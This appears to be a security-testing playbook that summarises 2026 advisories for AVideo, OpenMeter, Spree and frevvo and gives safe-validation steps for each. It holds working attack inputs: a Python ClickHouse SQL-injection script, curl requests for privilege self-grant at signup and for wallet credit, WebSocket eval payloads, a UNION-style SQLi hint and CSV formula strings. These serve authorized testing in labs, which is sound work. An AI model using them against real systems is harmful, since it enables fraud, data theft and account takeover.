# AVideo WebSocket/gallery/payment, OpenMeter JSONPath SQLi, and Spree CSV export boundaries

## Operator value

GitHub Advisory Database published a June 4, 2026 batch with reusable testing lessons for authorized web-app and SaaS assessments:

- AVideo YPTSocket issues anonymous WebSocket tokens and reflects connection metadata into admin-facing DOM without safe encoding: [GHSA-8whc-2wmv-ww35](https://github.com/advisories/GHSA-8whc-2wmv-ww35).
- AVideo YPTSocket's SQLite message handler can still deliver `autoEvalCodeOnHTML` when the payload is placed under a higher-priority `json` key instead of the sanitized `msg` path: [GHSA-2fhx-q92v-5fhv / CVE-2026-49279](https://github.com/advisories/GHSA-2fhx-q92v-5fhv).
- AVideo YouTubeAPI and Gallery views render YouTube titles, search strings, and category descriptions into HTML contexts without consistent output encoding: [GHSA-66q5-cj5g-wrfx / CVE-2026-50183](https://github.com/advisories/GHSA-66q5-cj5g-wrfx), [GHSA-hgjh-6wj8-gcgf / CVE-2026-50182](https://github.com/advisories/GHSA-hgjh-6wj8-gcgf), [GHSA-c8h8-vq34-9fw2 / CVE-2026-47694](https://github.com/advisories/GHSA-c8h8-vq34-9fw2).
- AVideo AuthorizeNet credits wallet balance from a client-supplied `amount` while the payment-success path is hardcoded true: [GHSA-9392-pj54-qqf8 / CVE-2026-47696](https://github.com/advisories/GHSA-9392-pj54-qqf8).
- AVideo API signup accepted privilege fields such as `emailVerified`, `canUpload`, `canStream`, and `canCreateMeet` on the CAPTCHA-only anonymous registration path: [GHSA-8j8m-p79x-g4jm / CVE-2026-33684](https://github.com/advisories/GHSA-8j8m-p79x-g4jm).
- OpenMeter meter creation interpolates JSONPath-like `valueProperty` / `groupBy` values into ClickHouse SQL after validation that does not make the value SQL-safe: [GHSA-wc3v-3457-c8cm / CVE-2026-8462](https://github.com/advisories/GHSA-wc3v-3457-c8cm).
- Spree customer export writes user-controlled customer/address fields into CSV cells that spreadsheet software may treat as formulas: [GHSA-xf4v-w5x5-pv79](https://github.com/advisories/GHSA-xf4v-w5x5-pv79).

The durable pattern: sinks often sit behind feature plugins, export jobs, WebSocket helper paths, or data-shaping fields that teams treat as internal plumbing. During a pentest, validate whether attacker-controlled bytes can cross those boundaries with a canary value and produce a privileged browser, billing, database, or desktop effect.

## Affected surfaces

| Surface | Affected versions | Fixed version | Boundary to test |
| --- | --- | --- | --- |
| AVideo / API / YPTSocket / YouTubeAPI / AuthorizeNet / Gallery | `WWBN/AVideo <= 29.0` in the older plugin advisories; `wwbn/avideo < 29.0` for signup permission self-grant | `29.0` for GHSA-8j8m-p79x-g4jm; no patched composer version listed for several older plugin advisories at publication time | anonymous or low-privileged input to account permissions, admin DOM, WebSocket evaluation, wallet credits, or gallery HTML |
| OpenMeter | `github.com/openmeterio/openmeter < 1.0.0-beta.228` | `1.0.0-beta.228` | authenticated tenant-supplied JSONPath to shared ClickHouse query text |
| Spree | `spree >= 5.2.0 < 5.2.8`, `>= 5.3.0 < 5.3.6`, `>= 5.4.0 < 5.4.3` | `5.2.8`, `5.3.6`, `5.4.3` | public customer fields to administrator-opened CSV export |

## Recon workflow

1. Confirm the program explicitly allows testing of plugin behavior, payment workflows, multi-tenant analytics, exports, and administrator-facing browser effects. Do not test real payment processors or trigger live admin sessions without written authorization.
2. Identify relevant packages from lockfiles, SBOMs, container images, and exposed app fingerprints:

   ```bash
   grep -R "WWBN/AVideo\|wwbn/avideo\|openmeterio/openmeter\|spree" \
     composer.lock go.mod Gemfile.lock package.json 2>/dev/null
   ```

3. For AVideo targets, only proceed past version triage when the relevant feature is reachable: API signup, `YPTSocket`, `YouTubeAPI`, `AuthorizeNet`, `YPTWallet`, or `Gallery`. A version-only report is weak without the enabled feature and vulnerable code path.
4. For OpenMeter, confirm the tenant model and whether low-privileged tenants can create meters. The high-value issue is cross-tenant data impact from a shared ClickHouse backend, not a standalone timing artifact.
5. For Spree, map whether public signup or customer self-service profile fields feed an administrator export workflow. The reportable boundary is customer-originated cell content reaching spreadsheet execution contexts.

## Safe validation patterns

### June 22 Authorize.Net webhook and Docker dotfile update

The June 22 scan added two AVideo operator checks that belong with this existing payment/plugin page rather than a duplicate alert:

- [GHSA-95jh-7r58-xmxw](https://github.com/advisories/GHSA-95jh-7r58-xmxw) / CVE-2026-33731: the Authorize.Net webhook path could treat a real transaction lookup as enough to continue even when the webhook signature was invalid, then trust attacker-controlled payload values for `amount` and `metadata.users_id`.
- [GHSA-wf69-r4mx-43rr](https://github.com/advisories/GHSA-wf69-r4mx-43rr) / CVE-2026-33692: the official Docker Compose layout mounted the project root into the Apache document root, making `.env` reachable as a static file in default deployments.

Operator value: payment integrations and containerized web-app defaults need separate checks for **signed processor event to local wallet credit** and **deployment file to public static route**. Keep both proofs in a lab or explicit test merchant environment.

Safe validation boundaries:

1. For Authorize.Net, use a sandbox merchant and disposable wallet. Send a paired baseline legitimate sandbox event and a canary event with an invalid signature but a real sandbox transaction ID. Report only whether the app rejects the invalid signature before wallet mutation; do not inflate real balances, target other users, or race production webhooks.
2. For payload precedence, compare the processor-fetched amount/user with the webhook payload amount/user using tiny synthetic values. Positive evidence is a lab ledger entry showing the payload won over authoritative processor data.
3. For Docker dotfiles, request only a synthetic `.env` in a disposable deployment or a canary hidden file containing no secrets. Evidence should show route reachability and headers/body marker presence, not real credentials.
4. Negative controls: unconditional signature rejection before transaction enrichment, processor API values overriding payload values, approval/status checks before `processSinglePayment()`, dotfile deny rules, and web roots that exclude project/config directories.

### June 23 AVideo Meet participant User-Agent update

GitHub Advisory Database added [GHSA-7cqp-7cfv-6c3q](https://github.com/advisories/GHSA-7cqp-7cfv-6c3q) for another anonymous-to-privileged-browser path in AVideo: the Meet plugin stored participant `User-Agent` values and later rendered them in the host/admin participant-management panel without output encoding.

Operator value: treat meeting, webinar, chat, support, and presence plugins as **anonymous connection metadata to administrator DOM** surfaces. This is adjacent to the existing YPTSocket metadata issue but uses a different source field and trigger path.

Safe validation boundaries:

1. Use a disposable public meeting in a lab instance and a test host/admin browser. Do not target real meetings, attendees, or administrators.
2. Join the meeting with a unique inert `User-Agent` marker that proves HTML interpretation without collecting cookies, local storage, meeting tokens, camera streams, or account data.
3. Open only the lab participant-management panel and capture the stored marker, source field, and DOM/screenshot evidence from the test account.
4. Negative controls: encode `User-Agent` on output, strip active markup on write, show participant metadata as text, and avoid trusting browser-supplied headers as admin-facing HTML.

Report title: **AVideo Meet participant User-Agent to admin DOM**. Evidence should include plugin enablement, meeting visibility, unauthenticated join path, redacted request headers, and test-admin rendering only.

### AVideo WebSocket metadata to admin DOM

Use an owned lab or a test admin browser. The canary should prove DOM interpretation without stealing cookies or triggering account actions.

1. Confirm `YPTSocket` is enabled and an unauthenticated caller can obtain a WebSocket token from the lab target.
2. Connect with a `page_title` canary that is visually obvious and harmless, such as an inert image-error marker that writes to `console.log`.
3. Observe whether an authenticated test-admin page rendering the online-users/debug panel receives and parses that canary as HTML.

Evidence should include the token-issuance response shape, the WebSocket URL with sensitive tokens redacted, the received broadcast field, and a screenshot or DOM snippet showing canary execution in the test account only.

### AVideo WebSocket message-key priority bypass

Look for patches that remove dangerous keys only from one object path. In a lab, send paired WebSocket messages that differ only in key placement:

```json
{"msg":{"autoEvalCodeOnHTML":"console.log('sanitized-canary')"}}
{"json":{"autoEvalCodeOnHTML":"console.log('priority-canary')"},"msg":"decoy"}
```

A strong finding shows that the `msg` path is stripped while the `json` path is delivered or evaluated. Do not use payloads that read cookies, local storage, messages, or private user data.

### AVideo payment-credit trust boundary

Only validate against a disposable lab wallet or explicit test merchant environment. The minimum safe proof is a tiny canary amount and before/after balance evidence:

```bash
curl -i -s -b 'PHPSESSID=TEST_USER_SESSION' \
  -X POST 'https://avideo.example.test/plugin/AuthorizeNet/processPayment.json.php' \
  --data 'amount=0.01&userData[note]=skillz-canary'
```

Report this only if the response and wallet ledger prove a credit occurred without a real payment token, processor transaction ID, signed webhook, server-side order record, or replay guard.

### June 23 AVideo FFmpeg command-sanitizer update

GitHub Advisory Database added [GHSA-wc3f-xc32-435f](https://github.com/advisories/GHSA-wc3f-xc32-435f) / CVE-2026-55173 for an incomplete fix in AVideo's `sanitizeFFmpegCommand`: a single `&` background operator could still reach the same `execAsync` `sh -c` sink.

Use this as a command-boundary check only in a lab or explicit media-processing scope:

1. Identify the feature path that accepts FFmpeg option strings or media-processing command fragments. Confirm it is reachable by the tested role; do not assume all AVideo deployments expose the same plugin path.
2. Submit paired baseline and canary values where the canary can only create an inert temp-file marker or echo a visible string in a disposable worker directory if shell interpretation occurs.
3. Do not transcode production media, start persistent background jobs, fetch external payloads, read host files, or modify shared encoder configuration.
4. Negative controls: shell metacharacters rejected before command construction, FFmpeg invoked as an argument array, allowed-option parsing instead of string concatenation, and worker users confined to disposable media directories.

Report title: **AVideo media option to FFmpeg shell command**. Evidence should include the role, feature/plugin path, sanitized command trace if available, temp marker result, worker user, and patched rejection.

### AVideo signup permission mass-assignment boundary

Use only a disposable lab instance or an explicit bug-bounty scope that permits account-registration testing. The valuable proof is that anonymous self-service signup can set server-trusted capability flags that should require an API secret or administrator action.

1. Create two registration attempts with the same CAPTCHA flow: one baseline without privilege fields and one canary request that includes only harmless capability flags needed for evidence.
2. Keep the account identity disposable and unique. Do not try to impersonate existing users or bypass CAPTCHA providers outside the program's allowed workflow.
3. After registration, inspect only the new test account's profile, API response, or low-risk feature gates to confirm whether `emailVerified`, upload, stream, or meet permissions were granted.

Example canary shape for a lab target:

```bash
curl -i -s 'https://avideo.example.test/plugin/API/set.json.php' \
  -X POST \
  --data 'APIName=signUp' \
  --data 'user=skillz_canary_001' \
  --data 'pass=DisposablePassword123!' \
  --data 'email=skillz-canary-001@example.invalid' \
  --data 'name=Skillz Canary' \
  --data 'captcha=VALID_LAB_CAPTCHA_TOKEN' \
  --data 'emailVerified=1' \
  --data 'canUpload=1' \
  --data 'canStream=1' \
  --data 'canCreateMeet=1'
```

Strong evidence includes the registration response, the absence of a valid `APISecret`, the CAPTCHA validation path, and a before/after capability comparison for the disposable account. Stop at capability proof; do not upload real media, start public streams, create meetings with real users, or use the elevated account to touch production content.

### October 23 frevvo/onPhase registration-identity and form-service SSRF update

The October 23 scan added two onPhase (frevvo) advisories that extend this page's signup mass-assignment class from **capability flags** to **identity binding**:

- [GHSA-542f-hr4v-mv7f / CVE-2026-19677](https://github.com/advisories/GHSA-542f-hr4v-mv7f) (critical): the public registration form in onPhase/frevvo 11.0.14 let an unauthenticated attacker authenticate as an **arbitrary tenant user** by supplying a valid tenant name plus an existing user identifier in registration parameters, obtaining TenantAdmin and Designer privileges, then reaching OS command execution. Registration parameters are not just capability carriers, identity-shaped fields (tenant, user id, email) are account-binding inputs when the form trusts them.
- [GHSA-qgfh-wgwf-xmcx / CVE-2026-19678](https://github.com/advisories/GHSA-qgfh-wgwf-xmcx) (high): the unauthenticated form service accepted an attacker-controlled URL on a publicly accessible form and fetched it, exposing internal Apache Solr data. Low-code/form platforms ship search and integration backends (Solr, embedded DBs) that the form's URL-shaped field can reach.

Operator rules:

1. On any public registration/enrollment form, send a battery of **identity-shaped** fields (tenant, tenantId, orgId, userId, uid, email, username) alongside the known capability fields (verified, role, admin, can*). Existence-oracle value first: differential responses on valid vs invalid tenant/user identifiers; takeover value if the session adopts the supplied identity.
2. Multi-tenant registration forms: prove cross-tenant binding only with your own disposable tenant/user pair in an authorized lab. Never enroll against another tenant's real user identifiers.
3. On form/BPM platforms, enumerate every field that renders or fetches a remote resource (file pickers, data-source connectors, webhook/submit URLs) as an SSRF leg; prove with owned callbacks and stop before querying internal search backends.

### AVideo gallery and third-party content encoding

Prefer source review plus a harmless rendering canary. Test each context independently: attribute, element body, hidden container, and pagination `href`.

```text
skillz-canary-<random>"><b data-skillz="canary">skillz</b>
```

A reportable issue should identify the exact source field (`search`, YouTube `snippet.title`, category description), the sink template, and the browser-parsed DOM. Avoid payloads that execute JavaScript on real users.

### OpenMeter JSONPath-to-SQL boundary

In an authorized lab tenant, use a time-delay canary to distinguish SQL interpretation from validation failure. Keep the delay small and run it against a local or test instance.

```python
import json, time, uuid
from urllib.request import Request, urlopen

api = "http://localhost:48888"
payload = "$.foo') UNION ALL SELECT toString(sleep(2)) FROM system.one --"
body = json.dumps({
    "slug": f"skillz_canary_{uuid.uuid4().hex[:8]}",
    "eventType": "skillz_canary",
    "aggregation": "SUM",
    "valueProperty": payload,
}).encode()
req = Request(f"{api}/api/v1/meters", data=body,
              headers={"Content-Type": "application/json"}, method="POST")
t0 = time.monotonic()
with urlopen(req, timeout=8) as r:
    print(r.status, round(time.monotonic() - t0, 3))
```

The advisory notes that the payload needs a syntactically valid JSONPath prefix such as `$.foo` before the quote. Evidence should include baseline timing, injected timing, the request body, and proof that the account used had only tenant-level permissions.

### Spree CSV formula injection

Use formula strings that visibly render as a formula without reaching out to external infrastructure:

```text
=HYPERLINK("https://example.invalid/skillz-canary","skillz-canary")
+SUM(1,1)
@SUM(1,1)
```

Create or update a test customer, request the customer export through an authorized admin/test workflow, and open the file in a safe spreadsheet environment with external links/macros disabled. Capture the raw CSV cell and the spreadsheet interpretation. Do not use DDE or command-execution formula payloads against real administrators.

## Evidence to capture

- Advisory ID, package version, enabled feature/plugin, and how the version was verified.
- The exact source-to-sink path: request parameter, WebSocket field, customer profile value, meter JSONPath, or export field.
- Minimal canary request and response output, with tokens, cookies, customer data, and secrets redacted.
- For browser issues: DOM evidence from a test account, not data from real administrators or customers.
- For payment or tenant-data issues: proof of impact using disposable lab records only.

## Report framing

Frame these as boundary failures rather than generic vulnerable-version findings:

- AVideo: feature-plugin and API plumbing lets unauthenticated, low-privileged, or third-party content become trusted account-permission, browser/script, or payment state.
- OpenMeter: JSONPath validation does not make a string safe for SQL construction in a shared analytics datastore.
- Spree: customer-originated data crosses into an administrator desktop execution context through CSV export.

Impact should be tied to the concrete enabled feature and demonstrated canary effect. Keep payloads inert and avoid collecting sensitive data.

## Sources

- GitHub Advisory Database: [GHSA-8whc-2wmv-ww35](https://github.com/advisories/GHSA-8whc-2wmv-ww35)
- AVideo project advisory: [GHSA-8whc-2wmv-ww35](https://github.com/WWBN/AVideo/security/advisories/GHSA-8whc-2wmv-ww35)
- GitHub Advisory Database: [GHSA-2fhx-q92v-5fhv / CVE-2026-49279](https://github.com/advisories/GHSA-2fhx-q92v-5fhv)
- AVideo project advisory: [GHSA-2fhx-q92v-5fhv](https://github.com/WWBN/AVideo/security/advisories/GHSA-2fhx-q92v-5fhv)
- GitHub Advisory Database: [GHSA-66q5-cj5g-wrfx / CVE-2026-50183](https://github.com/advisories/GHSA-66q5-cj5g-wrfx)
- GitHub Advisory Database: [GHSA-hgjh-6wj8-gcgf / CVE-2026-50182](https://github.com/advisories/GHSA-hgjh-6wj8-gcgf)
- GitHub Advisory Database: [GHSA-c8h8-vq34-9fw2 / CVE-2026-47694](https://github.com/advisories/GHSA-c8h8-vq34-9fw2)
- GitHub Advisory Database: [GHSA-9392-pj54-qqf8 / CVE-2026-47696](https://github.com/advisories/GHSA-9392-pj54-qqf8)
- GitHub Advisory Database: [GHSA-8j8m-p79x-g4jm / CVE-2026-33684](https://github.com/advisories/GHSA-8j8m-p79x-g4jm)
- AVideo project advisory: [GHSA-8j8m-p79x-g4jm](https://github.com/WWBN/AVideo/security/advisories/GHSA-8j8m-p79x-g4jm)
- GitHub Advisory Database: [GHSA-7cqp-7cfv-6c3q](https://github.com/advisories/GHSA-7cqp-7cfv-6c3q)
- GitHub Advisory Database: [GHSA-wc3v-3457-c8cm / CVE-2026-8462](https://github.com/advisories/GHSA-wc3v-3457-c8cm)
- OpenMeter project advisory: [GHSA-wc3v-3457-c8cm](https://github.com/openmeterio/openmeter/security/advisories/GHSA-wc3v-3457-c8cm)
- GitHub Advisory Database: [GHSA-xf4v-w5x5-pv79](https://github.com/advisories/GHSA-xf4v-w5x5-pv79)
- Spree project advisory: [GHSA-xf4v-w5x5-pv79](https://github.com/spree/spree/security/advisories/GHSA-xf4v-w5x5-pv79)

### December 7 AVideo partial prepared-statement SQLi (CVE-2026-33767 / [GHSA-fj74-qxj7-r3vc](https://github.com/advisories/GHSA-fj74-qxj7-r3vc), high, AVideo through 29.7.1, fixed 29.7.2)

In `objects/like.php`, the `getLike()` method constructs a SQL query using a prepared statement placeholder (`?`) for `users_id` but directly concatenates `$this->videos_id` into the query string without parameterization. An attacker who can control the `videos_id` value (via a crafted request) can inject arbitrary SQL, bypassing the partial prepared-statement protection. All other queries in the same file correctly use `?` placeholders for both columns.

Operator rules:

1. **Partial prepared statements are not prepared statements.** The advisory's primitive is a query with one parameterized column and one concatenated column; the fix parameterizes both. Battery: submit a like/dislike request with a crafted `videos_id` (e.g. `1 UNION SELECT ...`), confirm the query executes with the injected value.
2. **The file-level inconsistency is the tell.** The advisory's primitive is a file where all other queries use `?` placeholders for both columns; the fix parameterizes both. Grep for `?` placeholders in the same file and ask why this one query is different.
3. **The precondition is the like/dislike action.** The advisory's primitive is a like/dislike action; the fix parameterizes both columns. On authorized engagements, enumerate which like/dislike routes are reachable and which `videos_id` values they accept.
4. Validation: lab AVideo instance, synthetic `videos_id` values, no production data.
